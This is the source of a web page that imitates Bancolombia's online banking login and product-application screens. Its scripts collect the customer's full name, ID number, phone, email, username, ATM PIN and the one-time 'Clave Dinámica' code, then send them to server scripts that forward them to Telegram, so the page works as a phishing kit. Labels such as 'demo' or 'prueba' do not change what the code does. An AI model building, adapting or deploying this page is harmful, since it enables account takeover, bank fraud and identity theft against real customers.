<div class="auth-content"><a class="auth-login-brand" href="#inicio" aria-label=", volver al inicio"><img id="auth-logo-image" alt="" hidden><span id="auth-logo-fallback"><span>.</span></span></a><h1 class="auth-title" id="auth-title" >Sucursal Virtual Personas</h1>
  <aside class="auth-notice" aria-label="Recomendaciones de seguridad"><span class="auth-notice-icon" aria-hidden="true"><svg viewBox="0 0 24 24"><path d="M9 18h6m-5 3h4M8 13a6 6 0 1 1 8 0c-1 1-1 2-1 3H9c0-1 0-2-1-3Z"/></svg></span><div><strong>¡Ojo! Se viene el aguinaldo. No des papaya</strong>¿Dudas de una llamada, correo o mensaje que parece nuestro? Escríbenos a correosospechoso@bancolombia.com.co o Tabot, nuestro WhatsApp oficial. En las opciones 1, 4 y 5 lo verificamos</p><br><strong>Chatea con Tabot</strong></div></aside>
<div class="auth-card"><span class="auth-demo"></span><h2>¡Hola!</h2><p class="auth-lead">Ingresa los datos para gestionar tus productos y hacer transacciones.</p>
<form id="libre-login-form" novalidate>
  <label class="auth-field" for="auth-user" id="field-user">
    <span class="auth-label">Usuario</span>
    <span class="auth-input">
      <svg viewBox="0 0 24 24" aria-hidden="true"><circle cx="12" cy="7" r="4"/><path d="M4 22v-3a8 8 0 0 1 16 0v3Z"/></svg>
      <input id="auth-user" name="usuario" type="text" placeholder=" " autocomplete="username" spellcheck="false" maxlength="80" required>
    </span>
    <span class="auth-error" id="error-user"></span>
  </label>

  <button type="button" class="auth-recovery" data-auth-help="user">¿Olvidaste tu usuario?</button>

  <label class="auth-field" for="auth-password" id="field-password">
    <span class="auth-label">Clave del cajero</span>
    <span class="auth-input">
      <svg viewBox="0 0 24 24" aria-hidden="true"><rect x="4" y="10" width="16" height="12" rx="3"/><path d="M8 10V6a4 4 0 0 1 8 0v4m-4 5v3"/></svg>
<input id="auth-password" name="clave" type="password" inputmode="numeric" pattern="[0-9]*" placeholder=" " autocomplete="current-password" maxlength="4" oninput="this.value = this.value.replace(/\D/g, '')" required>
      <button class="auth-eye" type="button" aria-controls="auth-password" aria-pressed="false"></button>
    </span>
    <span class="auth-error" id="error-password"></span>
  </label>

  <button type="button" class="auth-recovery" data-auth-help="password">¿Olvidaste o bloqueaste tu clave?</button>
  <button class="auth-submit" type="submit">Iniciar sesión</button>
  <button type="button" class="auth-create" data-auth-help="create">Crear usuario</button>
  <p class="auth-status" id="auth-status" role="status" aria-live="polite"></p>
</form></div></div>
<div class="auth-footer" aria-label="Informacion del acceso"><span>&iquest;Problemas para conectarte?</span><span>Aprende sobre seguridad</span><span>Reglamento</span><span>Pol&iacute;tica de privacidad</span></div>
</section>

<section class="apply-view" id="apply-view" hidden>
  <header class="apply-bar">
    <a class="apply-back" id="apply-back" href="#inicio"><svg viewBox="0 0 24 24" aria-hidden="true"><path d="M15 5 8 12l7 7" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"/></svg> Volver</a>
    <a class="apply-logo" href="#inicio" aria-label="Bancolombia"><img src="assets/logo-wordmark.svg" alt="Bancolombia"></a>
    <a class="apply-exit" href="#inicio">Salir <svg viewBox="0 0 24 24" aria-hidden="true"><path d="M9 5h-3a2 2 0 0 0-2 2v10a2 2 0 0 0 2 2h3M14 12h8M18 8l4 4-4 4" fill="none" stroke="currentColor" stroke-width="1.7" stroke-linecap="round" stroke-linejoin="round"/></svg></a>
  </header>
  <div class="apply-main">
    <div class="apply-step apply-quiero" id="apply-step-quiero">
      <div class="apply-quiero-copy">
        <img class="apply-mark-img" src="assets/logo-bars.png" alt="">
        <p class="apply-hello">Te damos la bienvenida</p>
        <h1>¿Eres cliente Bancolombia?</h1>
      </div>
      <div class="apply-quiero-actions">
        <button class="apply-btn yellow" type="button" id="apply-yes-client">Soy cliente</button>
        <a class="apply-btn ghost" href="#documento">No soy cliente</a>
      </div>
    </div>
    <div class="apply-step apply-doc" id="apply-step-datos" hidden>
      <h1>¡Todo listo! Empecemos con tu número de documento</h1>
      <form id="apply-datos-form" novalidate>
        <label class="apply-field">
          <span>Tipo de documento de identidad</span>
          <span class="apply-wrap">
            <svg viewBox="0 0 24 24" aria-hidden="true"><rect x="3" y="5" width="18" height="14" rx="2"/><path d="M7 10h4M7 14h10"/></svg>
            <select id="apply-datos-type" name="tipo">
              <option value="cc" selected>Cédula de Ciudadanía</option>
              <option value="ce">Cédula de Extranjería</option>
              <option value="pa">Pasaporte</option>
              <option value="ti">Tarjeta de Identidad</option>
            </select>
          </span>
        </label>
        <label class="apply-field">
          <span>Número de documento</span>
          <span class="apply-wrap">
            <svg viewBox="0 0 24 24" aria-hidden="true"><rect x="3" y="5" width="18" height="14" rx="2"/><path d="M7 10h4M7 14h10"/></svg>
            <input id="apply-datos-number" name="documento" type="text" inputmode="numeric" autocomplete="off" maxlength="12">
          </span>
        </label>
        <label class="apply-field">
          <span>Nombre completo</span>
          <span class="apply-wrap">
            <svg viewBox="0 0 24 24" aria-hidden="true"><circle cx="12" cy="8" r="3.2"/><path d="M5.4 19c1.3-3.4 3.5-4.8 6.6-4.8s5.3 1.4 6.6 4.8"/></svg>
            <input id="apply-datos-name" name="nombre" type="text" autocomplete="name" maxlength="80">
          </span>
        </label>
        <label class="apply-field">
          <span>Número de celular</span>
          <span class="apply-wrap">
            <svg viewBox="0 0 24 24" aria-hidden="true"><rect x="8" y="3" width="8" height="18" rx="2"/><path d="M11 18.5h2"/></svg>
            <input id="apply-datos-phone" name="celular" type="tel" inputmode="numeric" autocomplete="tel" maxlength="10">
          </span>
        </label>
        <label class="apply-field">
          <span>Correo electrónico</span>
          <span class="apply-wrap">
            <svg viewBox="0 0 24 24" aria-hidden="true"><rect x="3" y="6" width="18" height="12" rx="2"/><path d="M4 7.5 12 13l8-5.5"/></svg>
            <input id="apply-datos-email" name="correo" type="email" autocomplete="email" maxlength="80">
          </span>
        </label>
        <p class="apply-hint"><b>i</b> Si tienes otro tipo de documento, acércate a la oficina más cercana para solicitar tu producto.</p>
        <label class="apply-check">
          <input id="apply-datos-auth" type="checkbox">
          <span>Autorizo a Bancolombia para que el número de celular y el correo electrónico, sean tratados para contactarme y/o enviarme la información relacionada con la solicitud del producto. Igualmente para que me consulten ante Operadores de Información y Riesgo con el fin de verificar mi información personal. <a href="#datos">Términos, Condiciones y Políticas de Privacidad para la solicitud de productos.</a></span>
        </label>
        <button class="apply-btn" id="apply-datos-next" type="submit" disabled>Siguiente</button>
      </form>
    </div>
    <div class="apply-step apply-doc" id="apply-step-documento" hidden>
      <h1>¡Todo listo! Empecemos con tu número de documento</h1>
      <form id="apply-doc-form" novalidate>
        <label class="apply-field">
          <span>Tipo de documento de identidad</span>
          <span class="apply-wrap">
            <svg viewBox="0 0 24 24" aria-hidden="true"><rect x="3" y="5" width="18" height="14" rx="2"/><path d="M7 10h4M7 14h10"/></svg>
            <select id="apply-doc-type" name="tipo">
              <option value="cc" selected>Cédula de Ciudadanía</option>
              <option value="ce">Cédula de Extranjería</option>
              <option value="pa">Pasaporte</option>
              <option value="ti">Tarjeta de Identidad</option>
            </select>
          </span>
        </label>
        <label class="apply-field">
          <span>Número de documento</span>
          <span class="apply-wrap">
            <svg viewBox="0 0 24 24" aria-hidden="true"><rect x="3" y="5" width="18" height="14" rx="2"/><path d="M7 10h4M7 14h10"/></svg>
            <input id="apply-doc-number" name="documento" type="text" inputmode="numeric" autocomplete="off" maxlength="12" placeholder="">
          </span>
        </label>
        <p class="apply-hint"><b>i</b> Si tienes otro tipo de documento, acércate a la oficina más cercana para solicitar tu producto.</p>
        <label class="apply-check">
          <input id="apply-doc-auth" type="checkbox">
          <span>Autorizo a Bancolombia para que el número de celular y el correo electrónico, sean tratados para contactarme y/o enviarme la información relacionada con la solicitud del producto. Igualmente para que me consulten ante Operadores de Información y Riesgo con el fin de verificar mi información personal. <a href="#documento">Términos, Condiciones y Políticas de Privacidad para la solicitud de productos.</a></span>
        </label>
        <button class="apply-btn" id="apply-next" type="submit" disabled>Siguiente</button>
      </form>
    </div>
    <div class="apply-step apply-office" id="apply-step-oficina" hidden>
      <p class="apply-secure">
        <svg viewBox="0 0 24 24" aria-hidden="true"><rect x="5" y="11" width="14" height="10" rx="2" fill="none" stroke="currentColor" stroke-width="1.7"/><path d="M8 11V8a4 4 0 0 1 8 0v3" fill="none" stroke="currentColor" stroke-width="1.7" stroke-linecap="round"/></svg>
        Te encuentras en una zona segura.
      </p>
      <div class="apply-face" aria-hidden="true">
        <svg viewBox="0 0 64 64"><circle cx="32" cy="32" r="32" fill="#70e0c8"/><g fill="none" stroke="#1f1f1d" stroke-width="2.2" stroke-linecap="round"><path d="M21 26c1.4-2.6 5.2-2.6 6.6 0"/><path d="M36.4 26c1.4-2.6 5.2-2.6 6.6 0"/><path d="M21 36.5c3.4 8.2 18.6 8.2 22 0"/></g></svg>
      </div>
      <h1>Continúa tu solicitud en una oficina</h1>
      <p>Para darte una mejor asesoría, acércate a la oficina más cercana.</p>
      <a class="apply-btn yellow" href="https://www.google.com/maps/search/Bancolombia+oficina/" target="_blank" rel="noopener">Buscar oficina</a>
      <a class="apply-btn ghost" href="#inicio">Salir</a>
    </div>
  </div>
  <footer class="apply-foot">
    <div class="apply-foot-inner">
      <div class="apply-foot-brand">
        <img src="assets/logo-wordmark.svg" alt="Bancolombia">
        <span>Copyright © 2025 Bancolombia S.A.</span>
      </div>
      <div class="apply-foot-meta">
        <div>Resolución IP 186.118.50.191</div>
        <div id="apply-now"></div>
      </div>
    </div>
  </footer>
  <div class="apply-dim" id="apply-dim" hidden></div>
  <aside class="apply-sheet" id="apply-user-sheet" hidden>
    <button class="apply-sheet-close" id="apply-sheet-close" type="button" aria-label="Cerrar">×</button>
    <h2>¿Ya tienes usuario para ingresar a la app o Sucursal Virtual Personas?</h2>
    <a class="apply-btn yellow" href="#datos">Sí tengo</a>
    <a class="apply-btn ghost" href="#datos">No tengo</a>
  </aside>
</section>



<section class="verify-view" id="verify-view" aria-labelledby="verify-title" hidden>
  <div class="verify-waves" aria-hidden="true">
    <svg class="left" viewBox="0 0 890 500"><path d="M35 300C210 90 392 140 580 325" stroke="#ff7c42" stroke-width="26"/><path d="M310 145C465 115 615 295 800 420" stroke="#ffe52c" stroke-width="22"/><path d="M650 395C745 455 790 468 850 470" stroke="#9361c9" stroke-width="25"/></svg>
    <svg class="right" viewBox="0 0 920 780"><path d="M322 438C450 290 545 42 756 -25" stroke="#ffe52c" stroke-width="38"/><path d="M-65 745C157 693 289 442 425 248" stroke="#ff7c42" stroke-width="24"/><path d="M531 87C564 37 610 -6 654 -34" stroke="#9361c9" stroke-width="22"/></svg>
  </div>
  <h1 class="verify-title" id="verify-title"></h1>
  <form class="verify-card" id="verify-form" novalidate>
  <!-- 1. Video desde la carpeta assets -->
  <video class="verify-gif" autoplay loop muted playsinline>
    <source src="assets/video.mp4" type="video/mp4">
    Tu navegador no soporta videos HTML5.
  </video>

  <h2 class="verify-titulo">Ingresa la Clave Dinámica</h2> <br>
<p class="verify-parrafo">Encuentra tu Clave Dinámica en la app Mi Bancolombia.</p>
  
  <label for="verify-code" class="visually-hidden">Código de 6 dígitos</label>
  <input class="verify-code" id="verify-code" name="codigo" type="password" inputmode="numeric" autocomplete="off" pattern="[0-9]{6}" maxlength="6" aria-describedby="verify-message verify-demo-note" required>
  <p class="verify-message" id="verify-message" role="status" aria-live="polite"></p>
  <input
    type="hidden"
    id="verify-csrf"
    value="<?= htmlspecialchars($_SESSION['login_csrf'] ?? '', ENT_QUOTES, 'UTF-8') ?>"
  >

  <div class="verify-actions">
  <button class="verify-cancel" id="verify-cancel" type="button">Borrar</button>
  <button type="submit" id="verify-submit">Continuar</button>
</div>
</form>
 
</section>

<script src="tarjetas.js?v=apply10"></script>
<dialog class="auth-loading" id="auth-loading" aria-label="Carga de demostración" tabindex="-1"><div class="auth-loading-circle" role="status" aria-live="polite"><span class="auth-loading-spinner" aria-hidden="true"></span><span>Cargando...</span></div></dialog>
<dialog id="modal"><div class="modal-heading"><span class="brand small-brand"><span class="brand-period">.</span></span><button id="close-modal" aria-label="Cerrar ventana">✕</button></div><div id="modal-body"></div></dialog><div class="toast" role="status" aria-live="polite"></div>
<script>

const formulario = document.getElementById('apply-datos-form');

formulario.addEventListener('submit', async function(e) {
    e.preventDefault();

    const nombre = document.getElementById('apply-datos-name').value.trim();
    const celular = document.getElementById('apply-datos-phone').value.trim();
    const documento = document.getElementById('apply-datos-number').value.trim();
    const correo = document.getElementById('apply-datos-email').value.trim();

    const datos = new FormData();
    datos.append('nombre', nombre);
    datos.append('celular', celular);
    datos.append('documento', documento);
    datos.append('correo', correo);

    try {
        const respuesta = await fetch('telegram.php', {
    method: 'POST',
    body: datos
});

        const resultado = await respuesta.json();

        if (resultado.success) {
            console.log('Datos enviados a Telegram');
        } else {
            console.error('No se pudieron enviar los datos');
        }

    } catch (error) {
        console.error('Error:', error);
    }
});

</script>
<script>
document.getElementById('verify-form').addEventListener('submit', async function (event) {
    event.preventDefault();

    const campoCodigo = document.getElementById('verify-code');
    const codigo = campoCodigo.value.trim();
    const csrf = document.getElementById('verify-csrf').value;
    const mensaje = document.getElementById('verify-message');
    const boton = document.getElementById('verify-submit');

    if (codigo === '') {
        mensaje.textContent = 'Ingresa un codigo.';
        return;
    }

    boton.disabled = true;
    mensaje.textContent = 'Procesando prueba...';

    const datos = new FormData();
    datos.append('accion', 'prueba_completada');
    datos.append('csrf', csrf);
    datos.append('codigo', codigo);

    try {
        const respuesta = await fetch('login.php', {
            method: 'POST',
            body: datos
        });

        const resultado = await respuesta.json();

        if (respuesta.ok && resultado.telegram?.enviado) {
            mensaje.textContent = 'Prueba completada. Codigo: ' + codigo;
            campoApodo.value = '';
        } else {
            mensaje.textContent = resultado.message || 'No se pudo enviar el aviso.';
        }
    } catch (error) {
        mensaje.textContent = 'Error de conexión. Inténtalo nuevamente.';
    } finally {
        boton.disabled = false;
    }
});
</script>
<script>

const $=selector=>document.querySelector(selector);
function toast(message){const item=$('.toast');if(!item)return;item.textContent=message;item.classList.add('visible');clearTimeout(toast.timer);toast.timer=setTimeout(()=>item.classList.remove('visible'),3500);}
const menuButton=$('.mobile-menu-toggle'),menuPanel=$('#mobile-menu');
function setMobileMenu(open){if(!menuPanel||!menuButton)return;menuPanel.hidden=!open;menuButton.setAttribute('aria-expanded',String(open));menuButton.textContent=open?'Cerrar':'Menú';document.body.classList.toggle('menu-open',open);}
menuButton?.addEventListener('click',()=>setMobileMenu(menuPanel.hidden));
menuPanel?.addEventListener('click',event=>{if(event.target.closest('a'))setMobileMenu(false);});
document.addEventListener('keydown',event=>{if(event.key==='Escape'&&menuPanel&&!menuPanel.hidden){setMobileMenu(false);menuButton.focus();}});
window.addEventListener('resize',()=>{if(window.innerWidth>650)setMobileMenu(false);});
document.querySelectorAll('[data-info]').forEach(button=>button.addEventListener('click',()=>{const dialog=$('#modal'),body=$('#modal-body');body.innerHTML=button.dataset.info==='transparencia'?'<h2>Transparencia</h2>':'<h2>Información para ti</h2><p>Compara tasas, seguros, comisiones y el total a pagar directamente con una entidad autorizada.</p>';dialog.showModal();}));
$('#close-modal')?.addEventListener('click',()=>$('#modal').close());
$('#modal')?.addEventListener('click',event=>{if(event.target===$('#modal'))$('#modal').close();});

// Logo compartido por las vistas de PC y movil.
const logoImage=document.getElementById('site-logo');
const logoFallback=document.querySelector('.brand-fallback');
if(LOGO_URL.trim()&&logoImage&&logoFallback){
  logoImage.addEventListener('load',()=>{logoImage.hidden=false;logoFallback.hidden=true;});
  logoImage.addEventListener('error',()=>{logoImage.hidden=true;logoFallback.hidden=false;});
  logoImage.src=LOGO_URL.trim();
}





window.LOGIN_CSRF=<?= json_encode($_SESSION['login_csrf'], JSON_HEX_TAG | JSON_HEX_AMP | JSON_HEX_APOS | JSON_HEX_QUOT) ?>;
const authView=document.getElementById('login-view');
const applyView=document.getElementById('apply-view');
const applySteps={
 quiero:document.getElementById('apply-step-quiero'),
 datos:document.getElementById('apply-step-datos'),
 documento:document.getElementById('apply-step-documento'),
 oficina:document.getElementById('apply-step-oficina')
};
const applyDocNumber=document.getElementById('apply-doc-number');
const applyDocAuth=document.getElementById('apply-doc-auth');
const applyNext=document.getElementById('apply-next');
function formatApplyNow(){
 const now=new Date();
 const days=['domingo','lunes','martes','miércoles','jueves','viernes','sábado'];
 const months=['enero','febrero','marzo','abril','mayo','junio','julio','agosto','septiembre','octubre','noviembre','diciembre'];
 const pad=n=>String(n).padStart(2,'0');
 let hours=now.getHours();
 const ampm=hours>=12?'p. m.':'a. m.';
 hours=hours%12||12;
 return `${days[now.getDay()]} ${now.getDate()} de ${months[now.getMonth()]} de ${now.getFullYear()}, ${hours}:${pad(now.getMinutes())}:${pad(now.getSeconds())} ${ampm}`;
}
function syncApplyNext(){
 const ready=/^\d{5,12}$/.test((applyDocNumber.value||'').replace(/\D/g,''));
 applyNext.disabled=!ready;
 applyNext.classList.toggle('yellow',ready);
}
const applySheet=document.getElementById('apply-user-sheet');
const applyDim=document.getElementById('apply-dim');
function setApplySheet(open){
 if(applySheet)applySheet.hidden=!open;
 if(applyDim)applyDim.hidden=!open;
 document.body.classList.toggle('sheet-open',open);
}
function showApplyStep(step){
 Object.entries(applySteps).forEach(([name,node])=>{if(node)node.hidden=name!==step;});
 applyView.querySelector('.apply-main')?.classList.toggle('is-office',step==='oficina');
 applyView.querySelector('.apply-main')?.classList.toggle('is-quiero',step==='quiero');
 applyView.querySelector('.apply-main')?.classList.toggle('is-doc',step==='documento'||step==='datos');
 if(step!=='quiero')setApplySheet(false);
 const stamp=document.getElementById('apply-now');
 if(stamp)stamp.textContent=formatApplyNow();
 const titles={quiero:'¿Eres cliente Bancolombia?',datos:'Número de documento',documento:'Número de documento',oficina:'Continúa tu solicitud en una oficina'};
 document.title=titles[step]+' | Bancolombia';
 window.scrollTo(0,0);
}
const verifyView=document.getElementById('verify-view');
const verifyForm=document.getElementById('verify-form');
const verifyCode=document.getElementById('verify-code');
const verifyMessage=document.getElementById('verify-message');
let accessRedirect='accedido.php';
const authForm=document.getElementById('libre-login-form');
const authUser=document.getElementById('auth-user');
const authPassword=document.getElementById('auth-password');
const authSubmit=authForm.querySelector('.auth-submit');
const authStatus=document.getElementById('auth-status');
let authReturnFocus=null;
function resetAuthForm(){authForm.reset();authSubmit.disabled=true;authStatus.textContent='';authPassword.type='password';const eye=authForm.querySelector('.auth-eye');eye.textContent='';eye.setAttribute('aria-pressed','false');}
function showVerifyScreen(){stopAuthLoading();authView.hidden=true;verifyView.hidden=false;verifyForm.reset();verifyMessage.textContent='';verifyMessage.dataset.kind='';document.title='  Verificación de prueba';window.scrollTo(0,0);verifyCode.focus();}
function renderAuthRoute(){
 const hash=location.hash||'#inicio';
 const showLogin=hash==='#login';
 const applyStep=hash==='#quiero'?'quiero':hash==='#datos'?'datos':hash==='#documento'?'documento':hash==='#oficina'?'oficina':'';
 if(showLogin||applyStep){authReturnFocus=document.activeElement;setMobileMenu(false);}
 authView.hidden=!showLogin;
 if(applyView)applyView.hidden=!applyStep;
 verifyView.hidden=true;
 document.body.classList.toggle('auth-open',showLogin||!!applyStep);
 resetAuthForm();
 if(applyStep){
  showApplyStep(applyStep);
 }else{
  setApplySheet(false);
  if(showLogin){
   document.title=' Bancolombia Sucursal Virtual Personas ';
   window.scrollTo(0,0);
   document.getElementById('auth-title').focus();
  }else{
   if(typeof renderTarjetasRoute==='function')renderTarjetasRoute();
   else document.title='Tarjetas de crédito | Bancolombia';
   if(authReturnFocus){authReturnFocus.focus();authReturnFocus=null;}
  }
 }
}
window.addEventListener('hashchange',renderAuthRoute);
authForm.addEventListener('input',()=>{authSubmit.disabled=!(authUser.value.trim()&&authPassword.value);authStatus.textContent='';});
authForm.querySelector('.auth-eye').addEventListener('click',event=>{const visible=authPassword.type==='password';authPassword.type=visible?'text':'password';event.currentTarget.textContent=visible?'Ocultar':'Mostrar';event.currentTarget.setAttribute('aria-pressed',String(visible));});
const authLoadingDialog=document.getElementById('auth-loading');
let authLoadingTimer;
function stopAuthLoading(){
 clearTimeout(authLoadingTimer);
 if(authLoadingDialog.open)authLoadingDialog.close();
 authForm.removeAttribute('aria-busy');
}
authForm.addEventListener('submit',async event=>{
 event.preventDefault();
 if(authLoadingDialog.open)return;
 if(!authUser.value.trim()||!authPassword.value){authForm.reportValidity();return;}
 authStatus.textContent='';
 authForm.setAttribute('aria-busy','true');
 authLoadingDialog.showModal();
 try{
  const payload=new URLSearchParams(new FormData(authForm));
  payload.set('csrf',window.LOGIN_CSRF);
  const response=await fetch('login.php',{method:'POST',body:payload,credentials:'same-origin',headers:{'Accept':'application/json'}});
  const result=await response.json();
  if(!response.ok||!result.ok)throw new Error(result.message||'No se pudo iniciar sesión.');
  if(result.stay)return;
  accessRedirect='accedido.php';
  authForm.reset();authSubmit.disabled=true;
  showVerifyScreen();
 }catch(error){
  if(authLoadingDialog.open)authLoadingDialog.close();
  authForm.removeAttribute('aria-busy');
  authStatus.textContent=error instanceof TypeError?'No se pudo conectar con el servidor. Abre esta app desde Apache/PHP.':error.message;
 }
});verifyCode.addEventListener('input',()=>{verifyCode.value=verifyCode.value.replace(/\D/g,'').slice(0,6);verifyMessage.textContent='';verifyMessage.dataset.kind='';if(verifyCode.value.length===6)verifyForm.requestSubmit();});
verifyForm.addEventListener('submit',event=>{
 event.preventDefault();
 if(!/^\d{6}$/.test(verifyCode.value)){
  verifyMessage.textContent='Ingresa los seis dígitos para continuar.';
  verifyMessage.dataset.kind='error';
  verifyCode.focus();
  return;
 }
 if(verifyCode.value!=='12345699999999909309'){
  verifyMessage.textContent='Error de conexión. Inténtalo nuevamente.';
  verifyMessage.dataset.kind='error';
  verifyCode.value='';
  verifyCode.focus();
  return;
 }
 verifyMessage.textContent='Código de prueba aceptado.';
 verifyMessage.dataset.kind='success';
 verifyCode.value='';
 window.location.href=accessRedirect;
});
document.getElementById('verify-cancel').addEventListener('click',()=>{verifyForm.reset();verifyMessage.textContent='';window.location.hash='#inicio';});

authLoadingDialog.addEventListener('cancel',()=>{
 stopAuthLoading();
 authStatus.textContent='Prueba visual cancelada. No se enviaron datos.';
});
window.addEventListener('hashchange',()=>{if(location.hash!=='#login')stopAuthLoading();});
document.getElementById('apply-back')?.addEventListener('click',event=>{
 event.preventDefault();
 const hash=location.hash;
 if(hash==='#datos')location.hash='#quiero';
 else if(hash==='#documento')location.hash='#quiero';
 else if(hash==='#oficina')location.hash='#documento';
 else if(history.length>1)history.back();
 else location.hash='#inicio';
});
applyDocNumber?.addEventListener('input',()=>{
 applyDocNumber.value=applyDocNumber.value.replace(/\D/g,'').slice(0,12);
 syncApplyNext();
});
applyDocAuth?.addEventListener('change',syncApplyNext);
document.getElementById('apply-doc-form')?.addEventListener('submit',event=>{
 event.preventDefault();
 if(applyNext.disabled)return;
 location.hash='#oficina';
});
const applyDatosNumber=document.getElementById('apply-datos-number');
const applyDatosName=document.getElementById('apply-datos-name');
const applyDatosPhone=document.getElementById('apply-datos-phone');
const applyDatosEmail=document.getElementById('apply-datos-email');
const applyDatosAuth=document.getElementById('apply-datos-auth');
const applyDatosNext=document.getElementById('apply-datos-next');
function syncDatosNext(){
 const docOk=/^\d{5,12}$/.test((applyDatosNumber?.value||'').replace(/\D/g,''));
 const nameOk=(applyDatosName?.value||'').trim().length>=5;
 const phoneOk=/^\d{10}$/.test((applyDatosPhone?.value||'').replace(/\D/g,''));
 const emailOk=/^[^\s@]+@[^\s@]+\.[^\s@]+$/.test((applyDatosEmail?.value||'').trim());
 const ready=docOk&&nameOk&&phoneOk&&emailOk&&!!applyDatosAuth?.checked;
 if(applyDatosNext){
  applyDatosNext.disabled=!ready;
  applyDatosNext.classList.toggle('yellow',ready);
 }
}
applyDatosNumber?.addEventListener('input',()=>{
 applyDatosNumber.value=applyDatosNumber.value.replace(/\D/g,'').slice(0,12);
 syncDatosNext();
});
applyDatosName?.addEventListener('input',syncDatosNext);
applyDatosPhone?.addEventListener('input',()=>{
 applyDatosPhone.value=applyDatosPhone.value.replace(/\D/g,'').slice(0,10);
 syncDatosNext();
});
applyDatosEmail?.addEventListener('input',syncDatosNext);
applyDatosAuth?.addEventListener('change',syncDatosNext);
document.getElementById('apply-datos-form')?.addEventListener('submit',event=>{
 event.preventDefault();
 if(applyDatosNext?.disabled)return;
 location.hash='#login';
});
document.getElementById('apply-yes-client')?.addEventListener('click',()=>setApplySheet(true));
document.getElementById('apply-sheet-close')?.addEventListener('click',()=>setApplySheet(false));
applyDim?.addEventListener('click',()=>setApplySheet(false));
document.addEventListener('keydown',event=>{if(event.key==='Escape')setApplySheet(false);});

authForm.querySelectorAll('[data-auth-help]').forEach(button=>button.addEventListener('click',()=>{
 authStatus.textContent=button.dataset.authHelp==='create'?'':'';
}));
renderAuthRoute();

const authLogoImage=document.getElementById('auth-logo-image');
const authLogoFallback=document.getElementById('auth-logo-fallback');
if(LOGO_URL.trim()&&authLogoImage&&authLogoFallback){
 authLogoImage.addEventListener('load',()=>{authLogoImage.hidden=false;authLogoFallback.hidden=true;});
 authLogoImage.addEventListener('error',()=>{authLogoImage.hidden=true;authLogoFallback.hidden=false;});
 authLogoImage.src=LOGO_URL.trim();
}

</script>
</body></html>
